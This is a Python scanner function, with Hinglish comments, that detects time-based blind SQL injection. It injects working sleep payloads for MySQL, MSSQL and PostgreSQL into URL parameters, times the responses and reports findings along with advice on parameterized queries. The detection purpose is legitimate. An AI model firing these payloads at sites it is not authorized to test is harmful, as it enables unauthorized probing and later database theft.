import time
import asyncio
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

async def check_time_based_sqli(session, url):
    """Detect time-based SQL injection via response delay."""
    findings = []
    try:
        parsed = list(urlparse(url))
        query = parse_qs(parsed[4])
        
        # Agar URL mein koi parameter nahi hai toh skip karo
        if not query:
            return findings
        
        # Pehle 2 parameters test karo (time bachane ke liye)
        test_params = list(query.keys())[:2]
        
        for param in test_params:
            original_value = query[param][0]
            
            # 1. Baseline time measure karo (normal request)
            query[param] = [original_value]
            parsed[4] = urlencode(query, doseq=True)
            normal_url = urlunparse(parsed)
            
            start_baseline = time.time()
            try:
                async with session.get(normal_url, timeout=8) as resp:
                    await resp.text()
            except:
                continue
            baseline_time = time.time() - start_baseline
            
            # 2. Sleep payload ke saath test karo
            # MySQL, PostgreSQL, MSSQL ke liye alag payloads
            sleep_payloads = [
                f"{original_value}' OR SLEEP(5)-- -",           # MySQL
                f"{original_value}'; WAITFOR DELAY '0:0:5'-- -", # MSSQL
                f"{original_value}' OR pg_sleep(5)-- -",        # PostgreSQL
                f"{original_value}' AND SLEEP(5)-- -",          # Alternative MySQL
            ]
            
            for payload in sleep_payloads:
                query[param] = [payload]
                parsed[4] = urlencode(query, doseq=True)
                test_url = urlunparse(parsed)
                
                start_time = time.time()
                try:
                    async with session.get(test_url, timeout=10) as resp:
                        await resp.text()
                except asyncio.TimeoutError:
                    # Connection timeout (10s) – definitely vulnerable!
                    findings.append({
                        'finding_name': 'Time-Based SQL Injection',
                        'severity': 'Critical',
                        'description': f"Parameter '{param}' caused connection timeout (vulnerable to blind SQLi).",
                        'recommendation': 'Use parameterized queries (prepared statements) for ALL user inputs.',
                        'confidence': 98,
                        'fix_detail': {
                            'risk': 'Attackers can extract entire database contents without any output, one bit at a time.',
                            'steps': [
                                'Use prepared statements/parameterized queries for ALL database interactions.',
                                'Never concatenate user input directly into SQL queries.',
                                'Use an ORM like SQLAlchemy or Django ORM.',
                                'Apply database-level least privilege (read-only user for SELECT queries).',
                                'Enable query logging in development to detect unsafe queries.'
                            ]
                        }
                    })
                    break
                
                elapsed = time.time() - start_time
                # Agar response normal baseline se 4+ seconds zyada hai toh vulnerable
                if elapsed > baseline_time + 4.0:
                    findings.append({
                        'finding_name': 'Time-Based SQL Injection',
                        'severity': 'Critical',
                        'description': f"Parameter '{param}' caused {elapsed:.1f}s delay (baseline: {baseline_time:.1f}s) – vulnerable.",
                        'recommendation': 'Use parameterized queries (prepared statements) for ALL user inputs.',
                        'confidence': 95,
                        'fix_detail': {
                            'risk': 'Attackers can extract entire database contents without any output.',
                            'steps': [
                                'Use prepared statements for ALL database interactions.',
                                'Never concatenate user input into SQL queries.',
                                'Use an ORM (SQLAlchemy, Django ORM).',
                                'Implement query logging to detect unsafe queries.'
                            ]
                        }
                    })
                    break
                    
    except Exception as e:
        # Silently fail – don't let one check break the whole scan
        pass
    
    return findings
